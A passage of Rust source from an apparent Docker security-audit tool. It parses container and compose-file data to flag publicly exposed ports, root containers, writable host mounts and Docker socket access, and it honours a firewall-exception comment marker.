    /// Something else than Docker's restart policy starts it: Swarm, Kubernetes, or the person at the terminal.
    pub fn managed(&self) -> bool {
        !self.service.is_empty() || self.pod || self.one_off
    }

    /// Folders in volumes without a name.
    pub fn unnamed_volumes(&self) -> Vec<&str> {
        self.mounts.iter().filter(|m| m.unnamed).map(|m| m.target.as_str()).collect()
    }

    /// Root in the container is root on this server, and its main process runs as root.
    pub fn runs_as_root(&self) -> bool {
        self.uid.map_or(matches!(self.user.split(':').next(), None | Some("" | "root" | "0")), |uid| uid == 0)
    }

    /// Important folders of this server it can change: mounted writable, and it writes there as root.
    fn writes_on_host(&self) -> Vec<&str> {
        let mut out: Vec<&str> = self.mounts.iter().filter(|m| m.rw && m.kind == "bind").filter_map(|m| host_power(&m.source)).collect();
        out.sort();
        out.dedup();
        if self.runs_as_root() { out } else { Vec::new() }
    }

    /// It can give Docker orders: the socket is mounted, or for root a folder with the socket in it. Read-only does not
    /// help, a socket takes commands all the same.
    pub fn commands_docker(&self) -> bool {
        let holds_it = |m: &Mount| m.kind == "bind" && matches!(host_power(&m.source), Some("/" | "/run" | "/var/run"));
        self.docker_sock || (self.runs_as_root() && self.mounts.iter().any(holds_it))
    }

    /// `docker compose … <args>` for the project of this container, to run in its folder. Compose remembers nothing of how a
    /// project was started: without the same files, name and variables it creates other containers, or a second project
    /// next to the first one, with volumes of its own.
    fn compose_cmd(&self, args: &str) -> String {
        let dir = self.project_dir.trim_end_matches('/');
        // in the project's folder, the name is enough
        let inside = |path: &str| if dir.is_empty() { None } else { path.strip_prefix(dir)?.strip_prefix('/').map(String::from) };
        let short = |path: &str| util::shell_word(&inside(path).unwrap_or_else(|| path.to_string()));
        let mut words = vec![if self.standalone { "docker-compose" } else { "docker compose" }.to_string()];
        if !self.project.is_empty() && self.project != default_project(dir) {
            words.push(format!("-p {}", util::shell_word(&self.project)));
        }
        let files: Vec<&str> = self.compose.iter().flat_map(|(files, _)| files.split(',')).filter(|f| !f.is_empty()).collect();
        if self.other_files {
            words.extend(files.iter().map(|f| format!("-f {}", short(f))));
            // else the folder of the first file is the one of the project
            if let Some((folder, _)) = files.first().and_then(|f| f.rsplit_once('/'))
                && !dir.is_empty()
                && folder != dir
            {
                words.push(format!("--project-directory {}", util::shell_word(dir)));
            }
        }
        // the file it reads by itself
        if self.env_files != format!("{}/.env", dir) {
            words.extend(self.env_files.split(',').filter(|f| !f.is_empty()).map(|f| format!("--env-file {}", short(f))));
        }
        words.push(args.to_string());
        words.join(" ")
    }

    /// `in /srv/shop: docker compose pull && docker compose up -d`
    pub fn compose_in(&self, args: &[&str]) -> String {
        let piped = self.compose.iter().any(|(files, _)| files.split(',').any(|f| f.ends_with("/-")));
        let place = match self.project_dir.as_str() {
            "" => "in the project's folder".to_string(),
            dir if self.project_away => {
                format!("where it was started ({} is not on this server: a Portainer stack, or another computer?)", dir)
            }
            dir if piped => format!("in {}, with the compose file through a pipe as at its start (-f -)", dir),
            dir => format!("in {}", dir),
        };
        format!("{}: {}", place, args.iter().map(|a| self.compose_cmd(a)).collect::<Vec<_>>().join(" && "))
    }

    /// Its image was built on this server: `docker compose pull` skips such a service, or stops at it. The compose file
    /// says so. Without it: no registry knows the image, or it has the name that compose makes up for its own ones
    /// (`shop-web`, `shop_web` in version 1).
    fn built_here(&self) -> bool {
        let image = image_ref(&self.image).unwrap_or_default();
        let made_up = |service: &str| ['-', '_'].iter().any(|c| image == format!("{}{}{}:latest", self.project, c, service));
        self.compose_builds.unwrap_or(self.image_local || self.compose.iter().any(|(_, service)| made_up(service)))
    }

    /// ` (compose: /srv/app/compose.yml, service db)` or empty.
    pub fn compose_hint(&self) -> String {
        match &self.compose {
            Some((file, svc)) if !file.is_empty() => format!(" (compose: {}, service {})", file, svc),
            _ => String::new(),
        }
    }

    fn describe(&self, p: &PortBinding) -> ExposedPort {
        let entry = find_entry(&self.compose_ports, p).cloned();
        let label = self.exception_label.as_deref().is_some_and(|l| label_covers(l, p.host_port));
        let bound = |ip: &str| self.ports.iter().any(|q| bare_ip(&q.host_ip) == ip && q.host_port == p.host_port && q.proto == p.proto);
        ExposedPort {
            binding: p.clone(),
            v6: bound("::"),
            service: internal_service(p.container_port, p.host_port),
            exception: label || entry.as_ref().is_some_and(|e| e.exception),
            note: entry.as_ref().filter(|e| e.exception).map(|e| e.note.clone()).unwrap_or_default(),
            entry,
        }
    }

    /// Ports published to everyone, each with its compose entry and whether it is public on purpose.
    pub fn exposure(&self) -> Vec<ExposedPort> {
        self.exposed().into_iter().map(|p| self.describe(p)).collect()
    }

    /// Public now and meant to be (a web port, or marked `sq-firewall-exception`), but written without an address: it
    /// follows the default bind. With a default of 127.0.0.1 it turns private the next time its container (docker run)
    /// or its network (compose) is created.
    pub fn unpinned_public(&self) -> Vec<ExposedPort> {
        self.exposure().into_iter().filter(|e| (e.exception || e.web()) && self.default_bound.contains(&e.binding.host_port)).collect()
    }

    /// Marked `sq-firewall-exception` (public on purpose) but bound to this host only, because it was written without
    /// an address and the default bind is 127.0.0.1: nobody outside reaches it.
    pub fn hidden_exceptions(&self) -> Vec<ExposedPort> {
        let mut out: Vec<ExposedPort> = Vec::new();
        for p in self.ports.iter().filter(|p| reach(&p.host_ip) == Reach::Local && self.default_bound.contains(&p.host_port)) {
            let e = self.describe(p);
            if e.exception && !out.iter().any(|o| o.binding.host_port == p.host_port && o.binding.proto == p.proto) {
                out.push(e);
            }
        }
        out
    }
}

/// A port a running container publishes.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExposedPort {
    pub binding: PortBinding,
    /// It is bound on every IPv6 address too.
    pub v6: bool,
    /// `postgres`, … for a database / internal port.
    pub service: Option<&'static str>,
    /// Its entry in the compose file, when found.
    pub entry: Option<ComposePort>,
    /// Public on purpose: `# sq-firewall-exception` on its compose line, or the container label.
    pub exception: bool,
    /// Why, from the compose line: `# sq-firewall-exception: client API` → `client API` (empty: none given).
    pub note: String,
}

impl ExposedPort {
    /// 80 / 443: a public reverse proxy is the normal case.
    pub fn web(&self) -> bool {
        self.service.is_none() && WEB_PORTS.contains(&self.binding.host_port)
    }
}

// ---------------------------------------------------------------------------------------------------------------------
// Compose `ports:` entries & `# sq-firewall-exception`
// ---------------------------------------------------------------------------------------------------------------------

/// Marks a published port as public on purpose, which turns its warning into a note: a comment on its compose
/// `ports:` line (`- 5244:5244 # sq-firewall-exception`), or for `docker run` a label
/// (`--label sq-firewall-exception=5244`: host ports separated by commas, or `all`).
pub const EXCEPTION: &str = "sq-firewall-exception";

/// One entry of a service's `ports:` list in a compose file.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct ComposePort {
    pub file: String,
    /// 1-based line of the entry (its `-`).
    pub line: usize,
    /// That line without its indentation, e.g. `- "5244:5244" # web ui`.
    pub text: String,
    /// The short-syntax value as written (`5244:5244`, `${PORT:-8080}:80`); empty for the long syntax.
    pub spec: String,
    /// The address in front of the port or in `host_ip:` (`127.0.0.1`, `::`); empty when none is given, `?` when it comes
    /// from a variable.
    pub address: String,
    /// Host port range; `None` when it isn't given (`- "80"`: a random host port) or not known.
    pub host: Option<(u16, u16)>,
    pub container: Option<(u16, u16)>,
    /// The number comes from a variable: `host` / `container` is only its default (`${PORT:-8080}`), or `None`.
    pub host_varies: bool,
    pub container_varies: bool,
    pub proto: String,
    /// Long syntax (`- target: 80` with `published:` / `host_ip:` keys).
    pub long: bool,
    /// One of a flow list on the `ports:` line itself (`ports: ["80:80", "443:443"]`).
    pub flow: bool,
    /// `sq-firewall-exception` in a comment on one of its lines.
    pub exception: bool,
    /// The reason written after the marker: `# sq-firewall-exception: client API` → `client API`.
    pub note: String,
}

impl ComposePort {
    fn take(&mut self, p: ShortPort) {
        (self.address, self.proto) = (p.address, p.proto);
        (self.host, self.host_varies) = (p.host, p.host_varies);
        (self.container, self.container_varies) = (p.container, p.container_varies);
    }
}

/// The name compose gives a project by itself: the one of its folder, in small letters and without special characters.
fn default_project(dir: &str) -> String {
    let name = dir.rsplit('/').next().unwrap_or(dir).to_lowercase();
    let kept: String = name.chars().filter(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_')).collect();
    kept.trim_start_matches(['-', '_']).to_string()
}

/// The compose files of a project as full paths, separated by commas like the label. Compose v1 wrote them as they
/// were given on its command line: a name without a folder in front is a file in the project's folder, and must never
/// be looked up in the folder sq happens to run in. One that can't be placed is left out.
pub fn compose_files(files: &str, dir: &str) -> String {
    let full = |f: &str| match f.strip_prefix('/') {
        Some(_) => Some(f.to_string()),
        None if dir.starts_with('/') => Some(format!("{}/{}", dir.trim_end_matches('/'), f.rsplit('/').next().unwrap_or(f))),
        None => None,
    };
    files.split(',').map(str::trim).filter(|f| !f.is_empty()).filter_map(full).collect::<Vec<_>>().join(",")
}

/// The reason after the marker in a comment: `sq-firewall-exception: client API` → `Some("client API")`, the bare
/// marker → `Some("")`, no marker → `None`.
pub fn exception_note(comment: &str) -> Option<String> {
    let (_, after) = comment.split_once(EXCEPTION)?;
    Some(after.trim_start().trim_start_matches(':').trim().to_string())
}

/// `5244` or `5244 (client API)`: a port public on purpose with its reason.
pub fn with_note(port: &str, note: &str) -> String {
    if note.is_empty() { port.to_string() } else { format!("{} ({})", port, note) }
}

/// (code, comment) of a YAML line: `#` starts a comment at the start or after whitespace, outside quotes.
fn split_comment(line: &str) -> (&str, &str) {
    let (mut single, mut double, mut prev) = (false, false, ' ');
    for (i, c) in line.char_indices() {
        match c {
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '#' if !single && !double && prev.is_whitespace() => return (&line[..i], &line[i + 1..]),
            _ => {}
        }
        prev = c;
    }
    (line, "")
}

fn indent_of(line: &str) -> usize {
    line.len() - line.trim_start_matches(' ').len()
}

/// (key, value) of a `key: value` / `key:` line, quotes around the key removed. `None` for anything else,
/// including `5244:5244` (no space after the colon) and `"127.0.0.1:80:80"`.
fn yaml_key(code: &str) -> Option<(&str, &str)> {
    let t = code.trim();
    let (key, rest) = match t.chars().next()? {
        q @ ('"' | '\'') => {
            let end = t[1..].find(q)? + 1;
            (&t[1..end], &t[end + 1..])
        }
        _ => {
            let (i, _) = t.char_indices().find(|&(i, c)| c == ':' && t[i + 1..].chars().next().is_none_or(char::is_whitespace))?;
            (&t[..i], &t[i..])
        }
    };
    let value = rest.strip_prefix(':')?;
    (value.is_empty() || value.starts_with(char::is_whitespace)).then(|| (key.trim(), value.trim()))
}

/// Stands next to every character that came from a variable (see `expand_defaults`).
const VARIED: char = '\u{1}';

/// `${PORT:-5244}` → its default; a variable without one becomes `?` (not a number). The real value is in `.env`, or was in
/// the shell that started the project: `VARIED` marks what can be something else (`settled` takes the marks out).
fn expand_defaults(s: &str) -> String {
    let mut out = String::new();
    let mut rest = s;
    while let Some(i) = rest.find('$') {
        out.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        let (default, tail) = match after.strip_prefix('{').and_then(|a| a.split_once('}')) {
            Some((body, tail)) => (body.split_once(":-").or_else(|| body.split_once('-')).map_or("?", |(_, d)| d), tail),
            None => ("?", after.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_')),
        };
        out.extend(default.chars().flat_map(|c| [VARIED, c]).chain([VARIED]));
        rest = tail;
    }
    out.push_str(rest);
    out
}

/// A part of what `expand_defaults` gave: its text, and whether a variable had a hand in it.
fn settled(part: &str) -> (String, bool) {
    (part.replace(VARIED, ""), part.contains(VARIED))
}

/// `5000-5010` / `5244` → a range.
fn port_range(s: &str) -> Option<(u16, u16)> {
    let s = s.trim();
    match s.split_once('-') {
        Some((a, b)) => Some((a.parse().ok()?, b.parse().ok()?)),
        None => s.parse().ok().map(|p| (p, p)),
    }
}

/// The short syntax of a published port: `[ip:][host:]container[/proto]`.
#[derive(Debug, Default, PartialEq, Eq)]
struct ShortPort {
    address: String,
    host: Option<(u16, u16)>,
    container: Option<(u16, u16)>,
    host_varies: bool,
    container_varies: bool,
    proto: String,
}

/// The address of a port entry; `?` when a variable gives it.
fn known_address(part: &str) -> String {
    match settled(part) {
        (_, true) => "?".to_string(),
        (address, false) => bare_ip(&address).to_string(),
    }
}

fn parse_short_port(spec: &str) -> ShortPort {
    let s = expand_defaults(spec.trim().trim_matches(['"', '\'']));
    let varies = s.contains(VARIED);
    let (s, proto) = match s.rsplit_once('/') {
        Some((a, p)) => (a.to_string(), settled(p).0),
        None => (s.clone(), "tcp".to_string()),
    };
    let (address, rest) = match s.strip_prefix('[') {
        Some(r) => r.split_once("]:").map(|(a, r)| (a.to_string(), r.to_string())).unwrap_or_default(),
        None => (String::new(), s),
    };
    let parts: Vec<&str> = rest.split(':').collect();
    let (address, host, container) = match parts.as_slice() {
        [c] => (address.as_str(), None, c),
        [h, c] => (address.as_str(), Some(h), c),
        [a, h, c] => (*a, Some(h), c),
        _ => return ShortPort { proto, host_varies: varies, container_varies: varies, ..Default::default() },
    };
    let port = |part: &str| {
        let (text, varies) = settled(part);
        (port_range(&text), varies)
    };
    let (host, host_varies) = host.map(|h| port(h)).unwrap_or_default();
    let (container, container_varies) = port(container);
    ShortPort { address: known_address(address), host, container, host_varies, container_varies, proto }
}

/// Byte offsets of `:` outside `${…}`.
fn top_colons(s: &str) -> Vec<usize> {
    let mut depth = 0usize;
    let mut out = Vec::new();
    for (i, c) in s.char_indices() {
        match c {
            '{' => depth += 1,
            '}' => depth = depth.saturating_sub(1),
            ':' if depth == 0 => out.push(i),
            _ => {}
        }
    }
    out
}

/// A short-syntax value published on one address: `5244:5244` → `127.0.0.1:5244:5244`, `0.0.0.0:80:80` /
/// `[::]:80:80` → `127.0.0.1:80:80`, `80` → `127.0.0.1::80`.
fn spec_on(spec: &str, address: &str) -> String {
    let s = spec.trim().trim_matches(['"', '\'']);
    let rest = match s.strip_prefix('[') {
        Some(r) => r.split_once("]:").map_or(s, |(_, r)| r),
        None => match top_colons(s).as_slice() {
            [first, _] => &s[first + 1..],
            _ => s,
        },
    };
    if top_colons(rest).is_empty() { format!("{}::{}", address, rest) } else { format!("{}:{}", address, rest) }
}

/// A short-syntax value published on 127.0.0.1 only (this host).
pub fn local_spec(spec: &str) -> String {
    spec_on(spec, LOCAL_BIND)
}

/// A short-syntax value published to everyone whatever the default bind is: `5244:5244` → `0.0.0.0:5244:5244`, and with
/// `v6` also `[::]:5244:5244`. Without an address Docker binds both, with one only that one.
pub fn public_specs(spec: &str, v6: bool) -> Vec<String> {
    let addresses: &[&str] = if v6 { &[ALL_BIND, ALL_BIND_V6] } else { &[ALL_BIND] };
    addresses.iter().map(|a| spec_on(spec, a)).collect()
}

fn compose_entry(lines: &[&str], idx: &[usize], file: &str) -> ComposePort {
    let first = idx[0];
    let body = split_comment(lines[first]).0.trim_start().trim_start_matches('-').trim();
    let note = idx.iter().find_map(|&i| exception_note(split_comment(lines[i]).1));
    let mut e = ComposePort {
        file: file.to_string(),
        line: first + 1,
        text: util::printable(lines[first], 200),
        proto: "tcp".to_string(),
        exception: note.is_some(),
        note: note.unwrap_or_default(),
        ..Default::default()
    };
    if yaml_key(body).is_some() {
        e.long = true;
        let codes = std::iter::once(body).chain(idx[1..].iter().map(|&i| split_comment(lines[i]).0));
        for (k, v) in codes.filter_map(yaml_key) {
            let value = expand_defaults(v.trim_matches(['"', '\'']));
            let (v, varies) = settled(&value);
            match k {
                "target" => (e.container, e.container_varies) = (port_range(&v), varies),
                "published" => (e.host, e.host_varies) = (port_range(&v), varies),
                "protocol" => e.proto = v,
                // an empty one is every address too, and the key is there: it has to be changed, not added
                "host_ip" => e.address = if value.is_empty() { ALL_BIND.to_string() } else { known_address(&value) },
                _ => {}
            }
        }
    } else {
        e.spec = body.trim_matches(['"', '\'']).to_string();
        e.take(parse_short_port(body));
    }
    e
}

/// The keys of `service` in the lines of a compose file: (line, name, value). Empty when the service is not in there.
fn service_keys<'a>(lines: &[&'a str], service: &str) -> Vec<(usize, &'a str, &'a str)> {
    let code = |i: usize| split_comment(lines[i]).0;
    let mut content = (0..lines.len()).filter(|&i| !code(i).trim().is_empty()).map(|i| (i, indent_of(lines[i])));

    // `services:` at the top level, then the service one level in
    if !content.by_ref().any(|(i, ind)| ind == 0 && yaml_key(code(i)).is_some_and(|(k, _)| k == "services")) {
        return Vec::new();
    }
    let mut level = None;
    let mut is_service = |(i, ind): (usize, usize)| match ind {
        0 => Some(None),
        _ if ind == *level.get_or_insert(ind) && yaml_key(code(i)).is_some_and(|(k, _)| k == service) => Some(Some(ind)),
        _ => None,
    };
    let Some(Some(level)) = content.by_ref().find_map(&mut is_service) else {
        return Vec::new();
    };
    let mut child = None;
    let own = content.take_while(|(_, ind)| *ind > level).filter(|(_, ind)| *ind == *child.get_or_insert(*ind));
    own.filter_map(|(i, _)| yaml_key(code(i)).map(|(name, value)| (i, name, value))).collect()
}

/// Does this compose file say how the image of `service` is built? `None`: the service is not in it, or a part of it
/// stands somewhere else.
fn compose_builds(text: &str, service: &str) -> Option<bool> {
    let lines: Vec<&str> = text.lines().collect();
    let keys = service_keys(&lines, service);
    let has = |list: &[&str]| keys.iter().any(|(_, name, _)| list.contains(name));
    if has(&["build"]) {
        return Some(true);
    }
    (has(&["image"]) && !has(&["extends", "<<"])).then_some(false)
}

/// The `ports:` entries of `service` in a compose file's text. A line scanner, not a YAML parser: a parser drops the
/// comments, which hold the `# sq-firewall-exception` marker.
pub fn compose_ports(text: &str, file: &str, service: &str) -> Vec<ComposePort> {
    // parts of it are printed: an ordinary user can have written it
    let cleaned: Vec<String> = text.lines().map(|l| util::printable_line(l, 2_000)).collect();
    let lines: Vec<&str> = cleaned.iter().map(String::as_str).collect();
    let code = |i: usize| split_comment(lines[i]).0;
    let blank = |i: usize| code(i).trim().is_empty();
    // (index, indent) of the lines with content (a comment-only line has none)
    let content: Vec<(usize, usize)> = (0..lines.len()).filter(|&i| !blank(i)).map(|i| (i, indent_of(lines[i]))).collect();
    let after = |start: usize| content.iter().copied().filter(move |&(i, _)| i > start);
    let Some((pline, _, value)) = service_keys(&lines, service).into_iter().find(|(_, name, _)| *name == "ports") else {
        return Vec::new();
    };

    if let Some(list) = value.strip_prefix('[') {
        return list
            .trim_end_matches(']')
            .split(',')
            .filter(|v| !v.trim().is_empty())
            .map(|v| {
                let mut e = ComposePort {
                    file: file.to_string(),
                    line: pline + 1,
                    text: util::printable(lines[pline], 200),
                    spec: v.trim().trim_matches(['"', '\'']).to_string(),
                    flow: true,
                    exception: split_comment(lines[pline]).1.contains(EXCEPTION),
                    note: exception_note(split_comment(lines[pline]).1).unwrap_or_default(),
                    ..Default::default()
                };
                e.take(parse_short_port(v));
                e
            })
            .collect();
    }

    // block list: an entry starts with `-`; deeper lines continue it (long syntax)
    let pind = indent_of(lines[pline]);
    let mut items: Vec<Vec<usize>> = Vec::new();
    let mut item_indent = None;
    for (i, ind) in after(pline) {
        let t = code(i).trim_start();
        let starts = t == "-" || t.starts_with("- ");
        match item_indent {
            None if starts && ind >= pind => {
                item_indent = Some(ind);
                items.push(vec![i]);
            }
            Some(ii) if starts && ind == ii => items.push(vec![i]),
            Some(ii) if ind > ii => items.last_mut().into_iter().for_each(|it| it.push(i)),
            _ => break,
        }
    }
    items.iter().map(|idx| compose_entry(&lines, idx, file)).collect()
}

/// The entry of the compose file(s) that published this port. A project can have several files and a service several
/// entries for one port (one per address), so the one that fits best counts: the host port has to match, then the port
/// in the container, then the address. Between equals the marker decides, then the later file, which adds to the first.
///
/// A number from a variable is only its default: the real one can be another, so it speaks for an entry, never against
/// it. When it is not the default and several entries are left, nobody can tell which one it is: none, unless all of
/// them have the marker. One that belongs to another port must never silence the warning about this one.
fn find_entry<'a>(entries: &'a [ComposePort], p: &PortBinding) -> Option<&'a ComposePort> {
    let within = |r: Option<(u16, u16)>, v: u16| r.is_some_and(|(a, b)| a <= v && v <= b);
    let score = |e: &ComposePort| {
        let proto = if e.proto.is_empty() { "tcp" } else { e.proto.as_str() };
        let (host, container) = (within(e.host, p.host_port), within(e.container, p.container_port));
        let fits = match (e.host.is_some() && !e.host_varies, e.container.is_some() && !e.container_varies) {
            (true, _) => host,
            // no number to compare (`- "80"`, `${PORT}:80`): the port in the container is all there is
            (false, true) => container,
            (false, false) => e.host_varies || e.container_varies,
        };
        let address = match e.address.as_str() {
            "" => reach(&p.host_ip) == Reach::Everyone,
            a => a == bare_ip(&p.host_ip),
        };
        // two entries can't both have the port: the number that is written there wins over a default
        let host = if !host { 0 } else { 1 + u8::from(!e.host_varies) };
        (fits && proto == p.proto).then_some((host, container, address))
    };
    let fitting: Vec<_> = entries.iter().filter_map(|e| Some((score(e)?, e))).collect();
    let best = fitting.iter().map(|(score, _)| *score).max()?;
    let equals: Vec<&ComposePort> = fitting.iter().filter(|(score, _)| *score == best).map(|(_, e)| *e).collect();
    let same = equals.iter().all(|e| !e.long && e.spec == equals[0].spec);
    if best.0 == 0 && !same && equals.len() > 1 && !equals.iter().all(|e| e.exception) {
        return None;
    }
    equals.iter().rfind(|e| e.exception).or(equals.last()).copied()
}

/// The `sq-firewall-exception` label covers this host port: `5244`, `5244,8080`, `5244/tcp`, `10000-10100`, `all`.
fn label_covers(label: &str, host_port: u16) -> bool {
    label
        .split([',', ' '])
        .map(str::trim)
        .filter(|x| !x.is_empty())
        .any(|x| x == "all" || port_range(x.split('/').next().unwrap_or(x)).is_some_and(|(a, b)| a <= host_port && host_port <= b))
}

/// What images of databases call the one they make at their first start.
const DATABASE_VARIABLES: &[&str] =
    &["POSTGRES_DB", "POSTGRESQL_DATABASE", "MYSQL_DATABASE", "MARIADB_DATABASE", "MONGO_INITDB_DATABASE", "MONGODB_DATABASE"];

/// Where images of databases write which version they hold: the official ones, Percona's and Bitnami's.
const VERSION_VARIABLES: &[&str] = &[
    "PG_MAJOR",
    "MYSQL_VERSION",
    "MARIADB_VERSION",
    "MONGO_VERSION",
    "PS_VERSION",
    "PSMDB_VERSION",
    "INFLUXDB_VERSION",
    "CASSANDRA_VERSION",
    "ARANGO_VERSION",
    "COUCHDB_VERSION",
    "APP_VERSION",
];

/// The number a version begins with: `8.4.3-1.el9` → `8.4.3`, `1:11.4.2+maria~ubu2404` → `11.4.2`, `17` → `17`.
fn leading_version(text: &str) -> Option<String> {
    // the epoch of a Debian package
    let text = text.split_once(':').map_or(text, |(_, version)| version);
    let end = text.find(|c: char| !(c.is_ascii_digit() || c == '.')).unwrap_or(text.len());
    let number = text[..end].trim_end_matches('.');
    (number.starts_with(|c: char| c.is_ascii_digit()) && number.len() <= 20).then(|| number.to_string())
}

/// A text of Docker's answer, as it can be printed. Labels, volumes and variables are often written by the author of the
/// image: control characters in them could wipe or fake lines of the terminal.
fn clean(v: &Value) -> String {
    v.as_str().map(|text| util::printable(text, 4_096)).unwrap_or_default()
}

/// Parse `docker inspect <id…>` (full JSON).
pub fn parse_inspect(out: &str) -> Vec<Container> {
    let Ok(Value::Array(list)) = serde_json::from_str::<Value>(out.trim()) else {
        return Vec::new();
    };
    let text = |v: Option<&Value>| v.map(clean).unwrap_or_default();
    list.iter()
        .map(|c| {
            let hc = &c["HostConfig"];
            let mut ports = Vec::new();
            if let Some(map) = c.pointer("/NetworkSettings/Ports").and_then(Value::as_object) {
                for (key, bindings) in map {
                    let (cport, proto) = key.split_once('/').unwrap_or((key, "tcp"));
                    for b in bindings.as_array().into_iter().flatten() {
                        if let (Ok(container_port), Ok(host_port)) = (cport.parse(), text(b.get("HostPort")).parse()) {
                            ports.push(PortBinding { host_ip: text(b.get("HostIp")), host_port, container_port, proto: proto.to_string() });
                        }
                    }
                }
            }
            ports.sort_by(|a, b| (a.host_port, &a.proto, &a.host_ip).cmp(&(b.host_port, &b.proto, &b.host_ip)));
            let mut default_bound: Vec<u16> = hc["PortBindings"]
                .as_object()
                .into_iter()
                .flat_map(|m| m.values())
                .flat_map(|v| v.as_array().into_iter().flatten())
                .filter(|b| text(b.get("HostIp")).is_empty())
                .filter_map(|b| text(b.get("HostPort")).parse().ok())
                .collect();
            default_bound.sort();
            default_bound.dedup();
            let mut caps: Vec<String> = hc["CapAdd"]
                .as_array()
                .into_iter()
                .flatten()
                .map(|cap| clean(cap).to_ascii_uppercase().trim_start_matches("CAP_").to_string())
                .collect();
            caps.sort();
            caps.dedup();
            let labels = &c["Config"]["Labels"];
            let label = |name: &str| text(labels.get(name));
            let project_dir = label("com.docker.compose.project.working_dir");
            let config_files = label("com.docker.compose.project.config_files");
            let mounts = parse_mounts(c, !config_files.is_empty());
            let max = text(hc.pointer("/LogConfig/Config/max-size"));
            let attached = c.pointer("/NetworkSettings/Networks").and_then(Value::as_object).into_iter().flatten();
            let variables = |names: &[&str]| -> Vec<String> {
                let all = c["Config"]["Env"].as_array().into_iter().flatten().map(clean);
                let set =
                    |v: String| v.split_once('=').filter(|(name, value)| names.contains(name) && !value.is_empty()).map(|(_, v)| v.into());
                all.filter_map(set).collect()
            };
            Container {
                id: text(c.get("Id")),
                name: text(c.get("Name")).trim_start_matches('/').to_string(),
                running: c["State"]["Running"].as_bool().unwrap_or(false),
                status: text(c.pointer("/State/Status")),
                memory_limit: hc["Memory"].as_u64().unwrap_or(0),
                restart: text(hc.pointer("/RestartPolicy/Name")),
                auto_remove: hc["AutoRemove"].as_bool().unwrap_or(false),
                driver: text(hc.pointer("/LogConfig/Type")),
                max_size: (!max.is_empty()).then_some(max),
                path: text(c.get("LogPath")),
                bytes: None,
                ports,
                default_bound,
                networks: Vec::new(),
                privileged: hc["Privileged"].as_bool().unwrap_or(false),
                caps,
                host_network: text(hc.get("NetworkMode")) == "host",
                network: text(hc.get("NetworkMode")),
                host_pid: text(hc.get("PidMode")) == "host",
                docker_sock: mounts.iter().any(|m| m.source.ends_with("docker.sock")),
                mounts,
                user: text(c.pointer("/Config/User")),
                pid: c["State"]["Pid"].as_u64().unwrap_or(0) as u32,
                uid: None,
                one_off: c["Config"]["AttachStdin"].as_bool() == Some(true) || label("com.docker.compose.oneoff") == "True",
                compose: (!config_files.is_empty())
                    .then(|| (compose_files(&config_files, &project_dir), label("com.docker.compose.service"))),
                project: label("com.docker.compose.project"),
                env_files: compose_files(&label("com.docker.compose.project.environment_file"), &project_dir),
                other_files: false,
                project_away: false,
                standalone: label("com.docker.compose.version").starts_with("1."),
                project_dir,
                attached: attached
                    .map(|(name, n)| (util::printable(name, 200), [text(n.get("IPAddress")), text(n.get("GlobalIPv6Address"))]))
                    .map(|(name, [v4, v6])| (name, if v4.is_empty() { v6 } else { v4 }))
                    .collect(),
                own_address: Vec::new(),
                service: label("com.docker.swarm.service.name"),
                ingress: false,
                pod: !label("io.kubernetes.pod.name").is_empty(),
                exception_label: labels.get(EXCEPTION).filter(|v| v.is_string()).map(clean),
                compose_ports: Vec::new(),
                compose_builds: None,
                image: text(c.pointer("/Config/Image")),
                image_id: text(c.get("Image")),
                image_built: None,
                image_newer: None,
                image_local: false,
                db_version: variables(VERSION_VARIABLES).iter().find_map(|v| leading_version(v)).unwrap_or_default(),
                pgdata: variables(&["PGDATA"]).pop().unwrap_or_default(),
                databases: variables(DATABASE_VARIABLES),
                command: [text(c.get("Path")), text(c.pointer("/Args/0"))].into_iter().filter(|w| !w.is_empty()).collect(),
                cmdline: [&c["Path"]]
                    .into_iter()
                    .chain(c["Args"].as_array().into_iter().flatten())
                    .filter_map(Value::as_str)
                    .map(String::from)
                    .collect(),
                podman: false,
                restart_count: c["RestartCount"].as_u64().unwrap_or(0),
                exit_code: c["State"]["ExitCode"].as_i64().unwrap_or(0),
                oom_killed: c["State"]["OOMKilled"].as_bool().unwrap_or(false),
                error: text(c.pointer("/State/Error")),
                created: docker_time(&text(c.get("Created"))),
                started: docker_time(&text(c.pointer("/State/StartedAt"))),
                finished: docker_time(&text(c.pointer("/State/FinishedAt"))),
                health: text(c.pointer("/State/Health/Status")),
                apparmor: text(c.get("AppArmorProfile")),
            }
        })
        .collect()
}

/// `docker service inspect <id…>`: the ports the services have on the routing mesh (publish mode `ingress`, the
/// default). Every node of the Swarm listens on them, whichever node runs the service, and no container shows them.
/// A port in `host` mode is not in here: the container of the task has it like any other container.
pub fn parse_services(out: &str) -> Vec<Container> {
    let Ok(Value::Array(list)) = serde_json::from_str::<Value>(out.trim()) else {
        return Vec::new();
    };
    let text = clean;
    list.iter()
        .filter_map(|s| {
            let ports: Vec<PortBinding> = s["Endpoint"]["Ports"]
                .as_array()?
                .iter()
                .filter(|p| p["PublishMode"].as_str() == Some("ingress"))
                .filter_map(|p| {
                    let port = |key: &str| p[key].as_u64().and_then(|n| u16::try_from(n).ok()).filter(|n| *n > 0);
                    Some(PortBinding {
                        host_ip: ALL_BIND.to_string(),
                        host_port: port("PublishedPort")?,
                        container_port: port("TargetPort")?,
                        proto: text(&p["Protocol"]),
                    })
                })
                .collect();
            let name = text(&s["Spec"]["Name"]);
            let labels = [&s["Spec"]["Labels"], &s["Spec"]["TaskTemplate"]["ContainerSpec"]["Labels"]];
            (!ports.is_empty()).then(|| Container {
                service: name.clone(),
                name,
                running: true,
                ingress: true,
                ports,
                exception_label: labels.iter().map(|l| &l[EXCEPTION]).find(|v| v.is_string()).map(clean),
                ..Default::default()
            })
        })
        .collect()
}

/// The ports of Swarm's routing mesh on a node that isn't a manager, where nobody can tell the services: what Docker
/// listens on for everyone, although no container here publishes it and it is not one of Docker's own ports.
pub fn unclaimed_ports(listeners: &[Listener], containers: &[Container], own: &[u16]) -> Option<Container> {
    let mut ports: Vec<PortBinding> = Vec::new();
    for l in listeners.iter().filter(|l| matches!(l.process.as_str(), "dockerd" | "docker-proxy") && l.is_public()) {
        let claimed = containers.iter().flat_map(|c| &c.ports).any(|p| p.host_port == l.port && p.proto == l.proto);
